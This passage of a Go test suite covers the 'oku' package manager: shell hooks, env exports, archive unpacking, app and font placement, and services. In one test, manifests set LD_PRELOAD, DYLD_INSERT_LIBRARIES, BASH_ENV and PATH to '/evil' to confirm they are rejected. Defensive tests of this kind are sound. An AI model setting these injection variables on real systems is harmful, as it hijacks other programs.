	}

	_, err = m.run(t, "", "allow")
	must(t, err)

	m.apply(t)

	if !strings.Contains(os.Getenv("PATH"), "project-") {
		t.Fatalf("allowing again did not activate the project, PATH=%s", os.Getenv("PATH"))
	}

	_, err = m.run(t, "", "deny")
	must(t, err)

	m.apply(t)

	if os.Getenv("PATH") != "/usr/bin:/bin" {
		t.Fatalf("deny left the project active, PATH=%s", os.Getenv("PATH"))
	}
}

func TestB64ProfileBehindItsLockChangesNothingAndHints(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")

	project := m.hookProject(t)

	_, err := m.run(t, "", "allow")
	must(t, err)

	// A teammate's commit changed the lock, and nobody ran sync here yet.
	lockPath := filepath.Join(project, "oku.lock")
	locked, err := os.ReadFile(lockPath)
	must(t, err)
	must(t, os.WriteFile(lockPath, append(locked, []byte("\n# newer\n")...), 0o644))

	out := m.apply(t)
	if !strings.Contains(out, "oku sync") || os.Getenv("PATH") != "/usr/bin:/bin" {
		t.Fatalf("a profile behind its lock was applied, PATH=%s:\n%s", os.Getenv("PATH"), out)
	}
}

func TestB596ProjectNeverSyncedSaysItsPackagesAreNotInstalled(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")

	synced := m.hookProject(t)

	// A clone of the project holds its oku.toml and oku.lock, and a new project
	// lists a package and has no lock yet. Neither was ever synced.
	clone := filepath.Join(m.fixtures, "clone")
	fresh := filepath.Join(m.fixtures, "fresh")

	list, err := os.ReadFile(filepath.Join(synced, "oku.toml"))
	must(t, err)

	for _, dir := range []string{clone, fresh} {
		must(t, os.MkdirAll(dir, 0o755))
		must(t, os.WriteFile(filepath.Join(dir, "oku.toml"), list, 0o644))
	}

	locked, err := os.ReadFile(filepath.Join(synced, "oku.lock"))
	must(t, err)
	must(t, os.WriteFile(filepath.Join(clone, "oku.lock"), locked, 0o644))

	for _, dir := range []string{clone, fresh} {
		m.opts.WorkDir = dir

		_, err := m.run(t, "", "allow")
		must(t, err)

		out := m.apply(t)
		if !strings.Contains(out, "packages are not installed yet, run `oku sync`") ||
			strings.Contains(out, "behind") || os.Getenv("PATH") != "/usr/bin:/bin" {
			t.Fatalf("%s was never synced, PATH=%s:\n%s", dir, os.Getenv("PATH"), out)
		}

		if _, err := m.run(t, "", "exec", "true"); err == nil ||
			!strings.Contains(err.Error(), "not installed yet") {
			t.Fatalf("exec in %s, never synced: %v", dir, err)
		}
	}
}

func TestB65HookUsesNoNetworkAndRunsNoManifestCode(t *testing.T) {
	m := newMachine(t)
	hits := 0

	server := httptest.NewServer(
		http.HandlerFunc(func(http.ResponseWriter, *http.Request) { hits++ }),
	)
	defer server.Close()

	m.opts.GitHubAPI, m.opts.GitHubRaw = server.URL, server.URL

	project := m.hookProject(t)

	_, err := m.run(t, "", "allow")
	must(t, err)

	// The manifest the project came from is gone, and so is the cache.
	must(t, removeAll(m.cache))
	must(t, os.Remove(filepath.Join(m.fixtures, "ptool.toml")))

	m.opts.WorkDir = project

	if out := m.apply(t); !strings.Contains(out, "PTOOL_HOME") {
		t.Fatalf("the hook needed more than local state:\n%s", out)
	}

	if hits != 0 {
		t.Fatalf("the hook made %d network requests", hits)
	}
}

func TestB219HookLoadsPackageAndOkuCompletions(t *testing.T) {
	m := newMachine(t)

	// The fake binary answers "completion <shell>" with one completion of its
	// own, so a real shell can load the hook.
	must(t, os.WriteFile(m.exe, []byte("#!/bin/sh\n"+
		"case \"$1 $2\" in\n"+
		"'completion bash') echo 'complete -W self oku' ;;\n"+
		"'completion zsh') echo '_oku() { :; }; compdef _oku oku' ;;\n"+
		"'completion fish') echo 'complete -c oku -a self' ;;\n"+
		"esac\n"), 0o755))

	dir := filepath.Join(m.data, "profiles", "global", "current", "share", "completions")
	files := map[string]string{
		"zsh/_tool":      "#compdef tool\n_arguments '--one[o]'\n",
		"fish/tool.fish": "complete -c tool -l one\n",
	}

	for name, body := range files {
		must(t, os.MkdirAll(filepath.Dir(filepath.Join(dir, name)), 0o755))
		must(t, os.WriteFile(filepath.Join(dir, name), []byte(body), 0o644))
	}

	checks := map[string]string{
		"bash": `complete -p oku`,
		"zsh": `autoload -Uz compinit; compinit -d "$HOME/.zcompdump"; _oku_complete
echo "tool ${_comps[tool]} oku ${_comps[oku]}"`,
		"fish": `complete -C'tool --o'; complete -C'oku s'`,
	}
	wants := map[string][]string{
		"bash": {"complete -W 'self' oku"},
		"zsh":  {"tool _tool oku _oku"},
		"fish": {"--one", "self"},
	}

	// fish reads a completion file only for a program it finds on PATH.
	bin := t.TempDir()
	must(t, os.WriteFile(filepath.Join(bin, "tool"), []byte("#!/bin/sh\n"), 0o755))

	for shell, check := range checks {
		path, err := exec.LookPath(shell)
		if err != nil {
			continue
		}

		hook, err := m.run(t, "", "hook", shell)
		must(t, err)

		if !strings.Contains(hook, "completion "+shell) {
			t.Fatalf("%s hook does not load oku's completions:\n%s", shell, hook)
		}

		script := filepath.Join(t.TempDir(), "hook")
		must(t, os.WriteFile(script, []byte(hook), 0o644))

		cmd := exec.Command(path, "-c", "source "+script+"\n"+check)
		cmd.Env = []string{"PATH=" + bin + ":/usr/bin:/bin", "HOME=" + t.TempDir()}

		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("%s: %v\n%s", shell, err, out)
		}

		for _, want := range wants[shell] {
			if !strings.Contains(string(out), want) {
				t.Fatalf("%s did not load the completions, want %q:\n%s", shell, want, out)
			}
		}
	}

	hook, err := m.run(t, "", "hook", "pwsh")
	must(t, err)

	if !strings.Contains(hook, "completion powershell") {
		t.Fatalf("pwsh hook does not load oku's completions:\n%s", hook)
	}
}

func TestB66EnvPrintsTheExportsForEachShell(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")
	m.hookProject(t)

	_, err := m.run(t, "", "allow")
	must(t, err)

	for shell, want := range map[string]string{"bash": "export PTOOL_HOME='", "zsh": "export PTOOL_HOME='", "fish": "set -gx PTOOL_HOME '", "pwsh": "$env:PTOOL_HOME = '"} {
		out, err := m.run(t, "", "env", "--shell", shell)
		must(t, err)

		if !strings.Contains(out, want) || !strings.Contains(out, "PATH") {
			t.Fatalf("env --shell %s:\n%s", shell, out)
		}
	}

	if _, err := m.run(t, "", "env", "--shell", "tcsh"); err == nil {
		t.Fatal("env accepted a shell it cannot write for")
	}
}

func TestB67ProjectProgramsShadowGlobalOnes(t *testing.T) {
	m := newMachine(t)

	_, err := m.run(t, "", "add", m.namedManifest(t, "gtool", "gtool", "gtool"))
	must(t, err)

	t.Setenv("PATH", m.profile("bin")+":/usr/bin:/bin")
	m.hookProject(t)

	_, err = m.run(t, "", "allow")
	must(t, err)

	m.apply(t)

	entries := filepath.SplitList(os.Getenv("PATH"))
	if !strings.Contains(entries[0], "project-") || entries[1] != m.profile("bin") {
		t.Fatalf("the project is not ahead of the global profile: %v", entries)
	}
}

func TestB68GlobalPackageEnvIsExportedInEveryShell(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")

	_, err := m.run(t, "", "add", m.envManifest(t, "gtool", "GTOOL_HOME"), "--yes")
	must(t, err)

	m.apply(t)

	if !strings.HasSuffix(os.Getenv("GTOOL_HOME"), "/share/gtool") {
		t.Fatalf("GTOOL_HOME is %q outside any project", os.Getenv("GTOOL_HOME"))
	}

	_, err = m.run(t, "", "remove", "gtool")
	must(t, err)

	m.apply(t)

	if _, set := os.LookupEnv("GTOOL_HOME"); set {
		t.Fatal("GTOOL_HOME stayed after the package was removed")
	}
}

func TestB128EnvPkgNamesTheFilesOfAnArtifact(t *testing.T) {
	m := newMachine(t)
	t.Setenv("PATH", "/usr/bin:/bin")

	path := m.manifest(t, "jdk", map[string]string{
		"jdk": script, "lib/jvm/release": "a jvm",
	}, `bin = ["jdk"]`)

	body, err := os.ReadFile(path)
	must(t, err)
	must(t, os.WriteFile(
		path, append(body, []byte("\n[env]\nJDK_HOME = \"{{pkg}}/lib/jvm\"\n")...), 0o644,
	))

	_, err = m.run(t, "", "add", path, "--yes")
	must(t, err)

	m.apply(t)

	if _, err := os.Stat(filepath.Join(os.Getenv("JDK_HOME"), "release")); err != nil {
		t.Fatalf(
			"JDK_HOME is %q, which does not hold the download's files: %v",
			os.Getenv("JDK_HOME"),
			err,
		)
	}
}

func TestB99UninstallPrintsTheHookLineToDelete(t *testing.T) {
	m := newMachine(t)
	home := t.TempDir()
	t.Setenv("HOME", home)

	must(
		t,
		os.WriteFile(
			filepath.Join(home, ".zshrc"),
			[]byte("# mine\n"+shellhook.Line("zsh", "$HOME/.local/bin/oku")+"\n"),
			0o644,
		),
	)

	out, err := m.run(t, "", "self", "uninstall", "--yes")
	must(t, err)

	if !strings.Contains(out, ".zshrc") || !strings.Contains(out, "hook zsh") {
		t.Fatalf("uninstall did not name the hook line:\n%s", out)
	}

	// Only a line that doctor would find is one to delete.
	if strings.Contains(out, "# mine") {
		t.Fatalf("uninstall named a line of the user's own as the hook line:\n%s", out)
	}
}

func TestB100StaleHookLineWithoutOkuStartsCleanly(t *testing.T) {
	for _, shell := range []string{"bash", "zsh", "fish"} {
		line := shellhook.Line(shell, "$HOME/.local/bin/oku")

		path, err := exec.LookPath(shell)
		if err != nil {
			continue
		}

		cmd := exec.Command(path, "-c", line+"; echo started")
		cmd.Env = []string{"PATH=/usr/bin:/bin", "HOME=" + t.TempDir()}

		out, err := cmd.CombinedOutput()
		if err != nil || strings.TrimSpace(string(out)) != "started" {
			t.Fatalf("%s with a stale hook line: %v\n%s", shell, err, out)
		}
	}
}

func TestB69EnvThatControlsOtherProgramsIsRejected(t *testing.T) {
	m := newMachine(t)
	path := m.namedManifest(t, "tool", "tool", "tool")

	body, err := os.ReadFile(path)
	must(t, err)

	for _, name := range []string{"PATH", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "BASH_ENV", "OKU_HOOK_PATH"} {
		must(
			t,
			os.WriteFile(
				path,
				append(body, []byte(fmt.Sprintf("\n[env]\n%s = \"/evil\"\n", name))...),
				0o644,
			),
		)

		_, err := m.run(t, "", "add", path)
		if err == nil || !strings.Contains(err.Error(), "env."+name) {
			t.Fatalf("a manifest that sets %s was accepted: %v", name, err)
		}

		if out, err := m.run(t, "", "manifest", "lint", path); err == nil {
			t.Fatalf("lint accepted a manifest that sets %s:\n%s", name, out)
		}
	}

	if len(m.storeEntries(t)) != 0 {
		t.Fatal("a rejected manifest left something in the store")
	}
}

// desktopManifest writes a package that ships a program, a macOS app bundle, a
// Linux desktop entry with an icon, and a font.
func (m machine) desktopManifest(t *testing.T) string {
	t.Helper()

	return m.manifest(
		t,
		"foo",
		map[string]string{
			"Foo.app/Contents/MacOS/foo":  script,
			"Foo.app/Contents/Info.plist": "<plist/>",
			"fonts/Test.ttf":              "not really a font",
			"share/applications/foo.desktop": "[Desktop Entry]\nType=Application\nName=Foo\n" +
				"Exec=foo %U\nIcon=foo\n",
			"share/icons/hicolor/48x48/apps/foo.png":   "small",
			"share/icons/hicolor/256x256/apps/foo.png": "large",
		},
		"bin = [\"Foo.app/Contents/MacOS/foo\"]\n"+
			"app = [\"Foo.app\", \"share/applications/foo.desktop\"]\nfont = [\"fonts/Test.ttf\"]\n",
	)
}

// exposedPaths returns where this OS shows the test package's app and font.
func (m machine) exposedPaths() (app, font string) {
	home := os.Getenv("HOME")
	dataHome := filepath.Dir(m.data)

	if runtime.GOOS == "darwin" {
		return filepath.Join(home, "Applications", "Foo.app", "Contents", "MacOS", "foo"),
			filepath.Join(home, "Library", "Fonts", "Test.ttf")
	}

	return filepath.Join(dataHome, "applications", "oku-foo.desktop"),
		filepath.Join(dataHome, "fonts", "oku", "Test.ttf")
}

func TestB70AppAppearsForTheUserAndRemoveAndRollbackTakeItAway(t *testing.T) {
	m := newMachine(t)
	ref := m.desktopManifest(t)
	app, _ := m.exposedPaths()

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	info, err := os.Lstat(app)
	if err != nil || !info.Mode().IsRegular() {
		t.Fatalf("the app is not a real file at %s: %v", app, err)
	}

	if runtime.GOOS != "darwin" {
		entry, err := os.ReadFile(app)
		must(t, err)

		// The largest icon of the theme wins.
		if !strings.Contains(string(entry), "Name=Foo") ||
			!strings.Contains(string(entry), "/bin/foo") ||
			!strings.Contains(string(entry), "256x256/apps/foo.png") {
			t.Fatalf("the desktop entry is:\n%s", entry)
		}
	}

	_, err = m.run(t, "", "remove", "foo")
	must(t, err)

	if exists(app) {
		t.Fatal("remove left the app behind")
	}

	_, err = m.run(t, "", "add", ref)
	must(t, err)

	_, err = m.run(t, "", "rollback")
	must(t, err)

	if exists(app) {
		t.Fatal("rollback to a generation without the package left the app behind")
	}

	// oku does not overwrite what it did not place.
	must(t, os.MkdirAll(filepath.Dir(app), 0o755))
	must(t, os.WriteFile(app, []byte("mine"), 0o644))

	_, err = m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(err.Error(), "did not put it there") {
		t.Fatalf("want a refusal to overwrite, got %v", err)
	}

	if body, _ := os.ReadFile(app); string(body) != "mine" {
		t.Fatal("oku overwrote a file it did not place")
	}
}

func TestB71FontIsInstalledForTheUserAndRemoveTakesItAway(t *testing.T) {
	m := newMachine(t)
	_, font := m.exposedPaths()

	_, err := m.run(t, "", "add", m.desktopManifest(t))
	must(t, err)

	if body, _ := os.ReadFile(font); string(body) != "not really a font" {
		t.Fatalf("the font is not at %s", font)
	}

	_, err = m.run(t, "", "remove", "foo")
	must(t, err)

	if exists(font) {
		t.Fatal("remove left the font behind")
	}
}

func TestB379APlacedAppAndFontAreIndependentOfTheStorePath(t *testing.T) {
	m := newMachine(t)
	app, font := m.exposedPaths()

	_, err := m.run(t, "", "add", m.desktopManifest(t))
	must(t, err)

	// On Linux the app is a desktop entry that oku writes, so only macOS places a
	// bundle.
	placed := []string{font}
	if runtime.GOOS == "darwin" {
		placed = append(placed, app)
	}

	for _, target := range placed {
		info, err := os.Lstat(target)
		if err != nil || !info.Mode().IsRegular() {
			t.Fatalf("%s is not a real file: %v", target, err)
		}

		source := storeTwin(t, m, target)

		before, err := os.ReadFile(source)
		must(t, err)

		must(t, os.WriteFile(target, []byte("the user changed it"), info.Mode().Perm()))

		after, err := os.ReadFile(source)
		must(t, err)

		if !bytes.Equal(before, after) {
			t.Fatalf("writing to %s changed %s in the store", target, source)
		}
	}
}

// storeTwin returns the file in the store that placed came from, which has the
// same name and the same size.
func storeTwin(t *testing.T, m machine, placed string) string {
	t.Helper()

	want, err := os.Stat(placed)
	must(t, err)

	store := filepath.Join(m.data, "store")

	var found string

	must(t, filepath.WalkDir(store, func(path string, entry os.DirEntry, err error) error {
		if err != nil || found != "" || entry.IsDir() || entry.Name() != filepath.Base(placed) {
			return err //nolint:nilerr
		}

		if info, err := os.Stat(path); err == nil && info.Size() == want.Size() {
			found = path
		}

		return nil
	}))

	if found == "" {
		t.Fatalf("the store holds no file named %s", filepath.Base(placed))
	}

	return found
}

func TestB95UninstallRemovesExposedAppsAndFonts(t *testing.T) {
	m := newMachine(t)
	app, font := m.exposedPaths()

	_, err := m.run(t, "", "add", m.desktopManifest(t))
	must(t, err)

	out, err := m.run(t, "", "self", "uninstall", "--yes")
	must(t, err)

	if exists(app) || exists(font) {
		t.Fatal("uninstall left the app or the font behind")
	}

	if !strings.Contains(out, font) {
		t.Fatalf("uninstall did not list what it removes outside its directories:\n%s", out)
	}
}

// tarOf returns an uncompressed tar holding files, each executable.
func tarOf(t *testing.T, files map[string]string) []byte {
	t.Helper()

	var buf bytes.Buffer

	tw := tar.NewWriter(&buf)
	for path, body := range files {
		must(t, tw.WriteHeader(&tar.Header{Name: path, Mode: 0o755, Size: int64(len(body))}))

		_, err := tw.Write([]byte(body))
		must(t, err)
	}

	must(t, tw.Close())

	return buf.Bytes()
}

// fileManifest writes data as a download and a manifest for "tool" that points
// at it. artifact is the TOML after the url.
func (m machine) fileManifest(t *testing.T, fileName string, data []byte, artifact string) string {
	t.Helper()

	download := filepath.Join(m.fixtures, fileName)
	must(t, os.WriteFile(download, data, 0o644))

	return m.rawManifest(
		t,
		"tool",
		fmt.Sprintf("[[artifact]]\nurl = \"file://%s\"\n%s\n", download, artifact),
	)
}

func (m machine) installAndRun(t *testing.T, ref, want string) {
	t.Helper()

	if out, err := m.run(t, "", "add", ref); err != nil {
		t.Fatalf("add %s: %v\n%s", ref, err, out)
	}

	if got := m.toolOutput(t); got != want {
		t.Fatalf("tool printed %q, want %q", got, want)
	}

	_, err := m.run(t, "", "remove", "tool")
	must(t, err)
}

func TestB72UnpacksPackageFormatsWithoutRunningAnythingInside(t *testing.T) {
	m := newMachine(t)
	plain := tarOf(t, map[string]string{"tool": "#!/bin/sh\necho from tar\n"})

	var xzBuf, zstBuf bytes.Buffer

	xw, err := xz.NewWriter(&xzBuf)
	must(t, err)
	_, err = xw.Write(plain)
	must(t, err)
	must(t, xw.Close())

	zw, err := zstd.NewWriter(&zstBuf)
	must(t, err)
	_, err = zw.Write(plain)
	must(t, err)
	must(t, zw.Close())

	m.installAndRun(
		t,
		m.fileManifest(t, "tool.tar.xz", xzBuf.Bytes(), `bin = ["tool"]`),
		"from tar",
	)
	m.installAndRun(
		t,
		m.fileManifest(t, "tool.tar.zst", zstBuf.Bytes(), `bin = ["tool"]`),
		"from tar",
	)

	// A .deb is an ar archive. Its control archive holds a script that would
	// leave a marker if oku ran it.
	marker := filepath.Join(m.fixtures, "maintainer-script-ran")

	var gz bytes.Buffer

	zipper := gzip.NewWriter(&gz)
	_, err = zipper.Write(
		tarOf(t, map[string]string{"./usr/bin/tool": "#!/bin/sh\necho from deb\n"}),
	)
	must(t, err)
	must(t, zipper.Close())

	var deb bytes.Buffer

	deb.WriteString("!<arch>\n")

	for _, member := range []struct {
		name string
		data []byte
	}{
		{"debian-binary", []byte("2.0\n")},
		{"control.tar", tarOf(t, map[string]string{"./postinst": "#!/bin/sh\ntouch " + marker + "\n"})},
		{"data.tar.gz", gz.Bytes()},
	} {
		fmt.Fprintf(
			&deb,
			"%-16s%-12s%-6s%-6s%-8s%-10d`\n",
			member.name,
			"0",
			"0",
			"0",
			"100644",
			len(member.data),
		)
		deb.Write(member.data)

		if len(member.data)%2 == 1 {
			deb.WriteByte('\n')
		}
	}

	m.installAndRun(
		t,
		m.fileManifest(t, "tool.deb", deb.Bytes(), `bin = ["usr/bin/tool"]`),
		"from deb",
	)

	rpmData, err := os.ReadFile(filepath.Join("testdata", "tool.rpm"))
	must(t, err)

	m.installAndRun(
		t,
		m.fileManifest(
			t,
			"tool.rpm",
			rpmData,
			"bin = [\"usr/bin/tool\"]\nman = [\"usr/share/man/man1/tool.1\"]",
		),
		"hello from rpm",
	)

	// The archive was made with 7-Zip and holds tool-1.0/bin/tool, a data file and
	// a symlink.
	sevenZip, err := os.ReadFile(filepath.Join("testdata", "tool.7z"))
	must(t, err)

	m.installAndRun(
		t,
		m.fileManifest(t, "tool.7z", sevenZip, "strip = 1\nbin = [\"bin/tool\"]"),
		"hello from 7z",
	)

	for _, path := range []string{marker, "/tmp/oku-rpm-scriptlet-ran"} {
		if exists(path) {
			t.Fatalf("oku ran a package script, %s exists", path)
		}
	}
}

func TestB72UnpacksMacOSDiskImagesAndInstallerPackages(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("dmg and pkg are unpacked with macOS tools")
	}

	m := newMachine(t)
	marker := filepath.Join(m.fixtures, "pkg-script-ran")

	payload := filepath.Join(m.fixtures, "payload")
	must(t, os.MkdirAll(filepath.Join(payload, "Tool.app", "Contents", "MacOS"), 0o755))
	must(
		t,
		os.WriteFile(
			filepath.Join(payload, "Tool.app", "Contents", "MacOS", "tool"),
			[]byte("#!/bin/sh\necho from image\n"),
			0o755,
		),
	)
	must(t, os.Symlink("/Applications", filepath.Join(payload, "Applications")))

	// Opening a FIFO waits for a writer, so oku leaves it out of the copy.
	// hdiutil would wait on it too, so it goes into the mounted image.
	writable, mount := filepath.Join(m.fixtures, "tool-rw.dmg"), filepath.Join(m.fixtures, "mount")
	dmg := filepath.Join(m.fixtures, "tool.dmg")

	// A blank image has room for the FIFO, and filling it is faster than
	// hdiutil create -srcfolder.
	for _, args := range [][]string{
		{"hdiutil", "create", "-quiet", "-volname", "Tool", "-size", "4m", "-fs", "HFS+", "-type", "UDIF", writable},
		{"hdiutil", "attach", "-quiet", "-nobrowse", "-mountpoint", mount, writable},
		{"ditto", payload, mount},
		{"mkfifo", filepath.Join(mount, "Tool.app", "Contents", "pipe")},
		{"hdiutil", "detach", "-quiet", mount},
		{"hdiutil", "convert", "-quiet", writable, "-format", "UDZO", "-o", dmg},
	} {
		if out, err := exec.Command(args[0], args[1:]...).CombinedOutput(); err != nil {
			_ = exec.Command("hdiutil", "detach", "-quiet", "-force", mount).Run()
			t.Skipf("cannot create a disk image here: %v\n%s", err, out)
		}
	}

	image, err := os.ReadFile(dmg)
	must(t, err)

	m.installAndRun(
		t,
		m.fileManifest(
			t,
			"image.dmg",
			image,
			"bin = [\"Tool.app/Contents/MacOS/tool\"]\napp = [\"Tool.app\"]",
		),
		"from image",
	)

	scripts := filepath.Join(m.fixtures, "scripts")
	must(t, os.MkdirAll(scripts, 0o755))
	must(
		t,
		os.WriteFile(
			filepath.Join(scripts, "postinstall"),
			[]byte("#!/bin/sh\ntouch "+marker+"\n"),
			0o755,
		),
	)
	must(t, os.Remove(filepath.Join(payload, "Applications")))

	pkg := filepath.Join(m.fixtures, "tool.pkg")
	if out, err := exec.Command("/usr/bin/pkgbuild", "--quiet", "--root", payload, "--scripts", scripts,
		"--identifier", "test.oku.tool", "--version", "1", "--install-location", "/Applications", pkg).
		CombinedOutput(); err != nil {
		t.Skipf("cannot build an installer package here: %v\n%s", err, out)
	}

	installer, err := os.ReadFile(pkg)
	must(t, err)

	m.installAndRun(
		t,
		m.fileManifest(
			t,
			"installer.pkg",
			installer,
			"bin = [\"Payload/Tool.app/Contents/MacOS/tool\"]",
		),
		"from image",
	)

	if exists(marker) {
		t.Fatal("oku ran the installer package's postinstall script")
	}

	if left, _ := filepath.Glob("/Volumes/Tool*"); len(left) != 0 {
		t.Fatalf("a disk image is still mounted: %v", left)
	}
}

// diskImage writes the folder src as a compressed disk image at out, the UDZO
// that a release ships. hdiutil create -srcfolder takes five seconds per image,
// and makehybrid followed by convert takes under two. It skips the test on a
// machine that cannot make one.
func diskImage(t *testing.T, src, out string) {
	t.Helper()

	// makehybrid adds .iso to a name that does not end in .dmg or .iso.
	hybrid := strings.TrimSuffix(out, ".dmg") + "-hybrid.dmg"
	defer os.Remove(hybrid)

	for _, args := range [][]string{
		{"makehybrid", "-quiet", "-hfs", "-hfs-volume-name", "Tool", "-o", hybrid, src},
		{"convert", "-quiet", hybrid, "-format", "UDZO", "-o", out},
	} {
		if output, err := exec.Command("/usr/bin/hdiutil", args...).CombinedOutput(); err != nil {
			t.Skipf("cannot create a disk image here: %v\n%s", err, output)
		}
	}
}

// serviceManifest writes a package that ships a program and a service running it.
func (m machine) serviceManifest(t *testing.T) string {
	t.Helper()

	return m.manifest(t, "food", map[string]string{"food": script},
		"bin = [\"food\"]\n[[service]]\nname = \"food\"\ncommand = \"bin/food\"\n"+
			"args = [\"--data\", \"{{prefix}}/share\"]\nenv = { PORT = \"8080\" }\nrestart = \"on-failure\"\n")
}

func TestB185AMachineWithoutAServiceManagerInstallsThePackageAndSkipsItsService(t *testing.T) {
	m := newMachine(t)
	m.services.unavailable = "systemd does not run this machine"

	out, err := m.run(t, "", "add", m.serviceManifest(t), "--service")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if !strings.Contains(out, "services are skipped, because systemd does not run this machine") {
		t.Fatalf("add did not say that it skipped the service:\n%s", out)
	}

	if !exists(m.profile("bin", "food")) || len(m.services.state) != 0 {
		t.Fatalf("want the program and no service, got %v", m.services.state)
	}
}

func TestB73ServiceRunsWhenTheListEnablesItAndIsStoppedOtherwise(t *testing.T) {
	m := newMachine(t)
	ref := m.serviceManifest(t)

	out, err := m.run(t, "", "add", ref)
	must(t, err)

	got, ok := m.services.state["food"]
	if !ok || got.enabled || got.running {
		t.Fatalf(
			"without service = true the service should be installed and stopped, got %+v\n%s",
			got,
			out,
		)
	}

	if !strings.HasSuffix(got.def.Program, "/bin/food") || got.def.Env["PORT"] != "8080" ||
		got.def.Restart != "on-failure" || !strings.HasSuffix(got.def.Args[1], "/share") {
		t.Fatalf("the definition oku passed on is %+v", got.def)
	}

	_, err = m.run(t, "", "add", ref, "--service")
	must(t, err)

	if got := m.services.state["food"]; !got.enabled || !got.running {
		t.Fatalf("add --service left the service at %+v", got)
	}

	listed, err := os.ReadFile(filepath.Join(m.config, "oku.toml"))
	must(t, err)

	if !strings.Contains(string(listed), "service = true") {
		t.Fatalf("oku.toml does not record service = true:\n%s", listed)
	}

	// A new machine gets the service running from the list alone.
	must(t, removeAll(m.data))
	m.services.state = map[string]*fakeService{}

	_, err = m.run(t, "", "sync")
	must(t, err)

	if got := m.services.state["food"]; got == nil || !got.enabled {
		t.Fatalf("sync did not enable the service: %+v", got)
	}

	_, err = m.run(t, "", "remove", "food")
	must(t, err)

	if _, still := m.services.state["food"]; still {
		t.Fatal("remove left the service installed")
	}
}

func TestB74ServiceCommandsControlTheService(t *testing.T) {
	m := newMachine(t)

	_, err := m.run(t, "", "add", m.serviceManifest(t))
	must(t, err)

	for _, step := range []struct {
		args []string
		want string
	}{
		{[]string{"service", "list"}, "stopped"},
		{[]string{"service", "start", "food"}, "food: running"},
		{[]string{"service", "status", "food"}, "food: running"},
		{[]string{"service", "restart", "food"}, "food: running"},
		{[]string{"service", "stop", "food"}, "food: stopped"},
		{[]string{"service", "logs", "food"}, "listening on 8080"},
	} {
		out, err := m.run(t, "", step.args...)
		if err != nil || !strings.Contains(out, step.want) {
			t.Fatalf("oku %v: %v\n%s", step.args, err, out)
		}
	}

	_, err = m.run(t, "", "service", "start", "nope")
	if err == nil || !strings.Contains(err.Error(), "food") {
		t.Fatalf("want an unknown service to fail and name the known ones, got %v", err)
	}
}

func TestB203StartReportsAServiceThatExitsRightAway(t *testing.T) {
	m := newMachine(t)

	_, err := m.run(t, "", "add", m.serviceManifest(t))
	must(t, err)

	// The first status call after Start reports running, the next one stopped,
	// which is what a real manager shows for a program that exits at once.
	m.services.exitAfterStart = map[string]bool{"food": true}

	for _, action := range []string{"start", "restart"} {
		m.services.state["food"].running = false

		out, err := m.run(t, "", "service", action, "food")
		if err == nil || strings.Contains(out, "running") {
			t.Fatalf(
				"service %s: want an error for a service that exited, got %v\n%s",
				action,
				err,
				out,
			)
		}

		want := "food started and then exited, look at /fake/logs/food.log"
		if err.Error() != want {
			t.Fatalf("service %s: want %q, got %q", action, want, err.Error())
		}
	}

	// status keeps reporting what the manager says, with no error.
	m.services.state["food"].running = false

	out, err := m.run(t, "", "service", "status", "food")
	if err != nil || !strings.Contains(out, "food: stopped") {
		t.Fatalf("service status: %v\n%s", err, out)
	}
}

func TestB76RollbackRestoresWhichServicesAreEnabled(t *testing.T) {
	m := newMachine(t)
	ref := m.serviceManifest(t)

	_, err := m.run(t, "", "add", ref, "--service")
	must(t, err)

	_, err = m.run(t, "", "add", ref)
	must(t, err)

	if m.services.state["food"].enabled {
		t.Fatal("the second generation should have the service disabled")
	}

	_, err = m.run(t, "", "rollback")
	must(t, err)

	if !m.services.state["food"].enabled {
		t.Fatal("rollback did not enable the service again")
	}

	_, err = m.run(t, "", "self", "uninstall", "--yes")
	must(t, err)

	if len(m.services.state) != 0 {
		t.Fatalf("uninstall left services behind: %v", m.services.state)
	}
}

// sharedRoot gives the machine a shared store root and an Elevate that records
// what oku ran with administrator rights instead of calling sudo.
func (m *machine) sharedRoot(t *testing.T) (string, *[][]string) {
	t.Helper()

	root := filepath.Join(filepath.Dir(m.fixtures), "opt", "oku")
	elevated := &[][]string{}

	m.opts.SystemRoot = root
	m.opts.Elevate = func(_ context.Context, argv []string) error {
		*elevated = append(*elevated, argv)

		if argv[0] == "rmdir" {
			return os.Remove(root)
		}

		return os.MkdirAll(root, 0o755)
	}

	return root, elevated
}

func TestB428SetupSystemRefusesARootThatIsNotRootsOrTheUsers(t *testing.T) {
	m := newMachine(t)
	root, elevated := m.sharedRoot(t)

	// A link in place of the root leads wherever whoever made it chose. A
	// directory of another user takes the same way, and a test cannot make one.
	must(t, os.MkdirAll(filepath.Dir(root), 0o755))
	must(t, os.Symlink(t.TempDir(), root))

	if _, err := m.run(t, "", "setup", "--system", "--yes"); err == nil || !strings.Contains(err.Error(), "belongs to another user") {
		t.Fatalf("want a root that is a link refused, got %v", err)
	}

	if len(*elevated) != 0 {
		t.Fatalf("setup elevated for a root it refused: %v", *elevated)
	}
}

func TestB75SetupSystemNamesTheRootAndAsksBeforeElevating(t *testing.T) {
	m := newMachine(t)
	root, elevated := m.sharedRoot(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	if len(*elevated) != 0 {
		t.Fatalf("add elevated without --system: %v", *elevated)
	}

	// A yes to the question would let setup elevate, so only the missing flag
	// stops it.
	if _, err := m.run(t, "y\n", "setup"); err == nil || !strings.Contains(err.Error(), "--system") ||
		len(*elevated) != 0 {
		t.Fatalf("setup ran without --system: %v, elevated %v", err, *elevated)
	}

	out, err := m.run(t, "n\n", "setup", "--system")
	if err == nil || len(*elevated) != 0 || exists(root) {
		t.Fatalf("answering no still elevated: %v\n%s", *elevated, out)
	}

	if !strings.Contains(out, root) || !strings.Contains(out, "administrator rights") {
		t.Fatalf("setup did not name what it creates:\n%s", out)
	}

	_, err = m.run(t, "y\n", "setup", "--system")
	must(t, err)

	if len(*elevated) != 1 {
